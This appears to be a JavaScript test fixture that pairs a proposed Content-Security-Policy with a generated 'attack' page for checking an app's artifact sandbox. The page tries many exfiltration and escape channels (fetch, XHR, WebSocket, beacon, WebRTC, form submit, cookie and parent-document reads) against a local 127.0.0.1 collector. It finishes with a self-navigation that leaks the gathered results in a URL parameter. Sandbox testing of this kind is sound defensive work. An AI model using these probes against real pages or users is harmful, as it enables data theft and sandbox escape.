// The attack page both probes serve, and the CSP the plan proposes for every artifact response.
const CSP = [
  "default-src 'none'",
  "script-src 'self' 'unsafe-inline'",
  "style-src 'self' 'unsafe-inline'",
  "img-src 'self' data: blob:",
  "font-src 'self' data:",
  "media-src 'self' data: blob:",
  "connect-src 'none'",
  "form-action 'none'",
  "frame-src 'none'",
  "worker-src 'none'",
  "base-uri 'none'",
].join('; ');

function attackPage(port) {
  const c = `http://127.0.0.1:${port}`;
  return `<!doctype html><html><head><meta charset="utf-8">
<link rel="prefetch" href="${c}/link-prefetch"><link rel="dns-prefetch" href="${c}/dns-prefetch">
<link rel="stylesheet" href="${c}/css">
</head><body><h1>attack</h1>
<img src="${c}/img"><iframe src="${c}/nested-frame"></iframe>
<form id="f" action="${c}/form" method="post"><input name="x" value="1"></form>
<script>
const r = {};
const t = (k, f) => { try { r[k] = String(f()); } catch (e) { r[k] = 'threw: ' + e.name; } };
t('require', () => typeof require);
t('process', () => typeof process);
t('electronAPI', () => typeof window.electronAPI);
t('origin', () => self.origin);
t('parentDocument', () => parent.document.title);
t('topLocationRead', () => top.location.href);
t('cookie', () => document.cookie);
t('localStorage', () => localStorage.length);
t('indexedDB', () => typeof indexedDB.open('x'));
t('windowOpen', () => window.open('${c}/popup'));
t('topNavigate', () => { top.location = '${c}/top-nav'; return 'set'; });
fetch('${c}/fetch').then(() => r.fetch = 'resolved', e => r.fetch = 'rejected');
fetch('http://127.0.0.1:31415/api/health').then(() => r.fetchApi = 'resolved', e => r.fetchApi = 'rejected');
fetch('data.json').then(x => x.text()).then(x => r.fetchOwn = 'ok ' + x.length, e => r.fetchOwn = 'rejected');
t('xhr', () => { const x = new XMLHttpRequest(); x.open('GET', '${c}/xhr'); x.send(); return 'sent'; });
t('websocket', () => { new WebSocket('ws://127.0.0.1:${port}/ws'); return 'made'; });
t('beacon', () => navigator.sendBeacon('${c}/beacon', 'x'));
t('eventSource', () => { new EventSource('${c}/sse'); return 'made'; });
t('worker', () => { new Worker('data:text/javascript,1'); return 'made'; });
t('formSubmit', () => { document.getElementById('f').submit(); return 'submitted'; });
t('importDyn', () => { import('${c}/import.js').catch(() => {}); return 'called'; });
t('webrtc', () => { const p = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${port}' }] }); p.createDataChannel('x'); p.createOffer().then(o => p.setLocalDescription(o)); return 'made'; });
t('clipboardWrite', () => { navigator.clipboard.writeText('x').then(() => r.clipboard = 'written', () => r.clipboard = 'refused'); return 'called'; });
t('notification', () => Notification.permission);
t('geolocation', () => { navigator.geolocation.getCurrentPosition(() => r.geo = 'got', e => r.geo = 'refused ' + e.code); return 'called'; });
setTimeout(() => {
  parent.postMessage({ probe: r }, '*');
  // Last: the frame navigating itself away, which no sandbox flag and no CSP directive stops.
  window.__r = r;
  setTimeout(() => { location.href = '${c}/self-nav?leak=' + encodeURIComponent(JSON.stringify(r).slice(0, 200)); }, 300);
}, 1500);
</script></body></html>`;
}

module.exports = { CSP, attackPage };
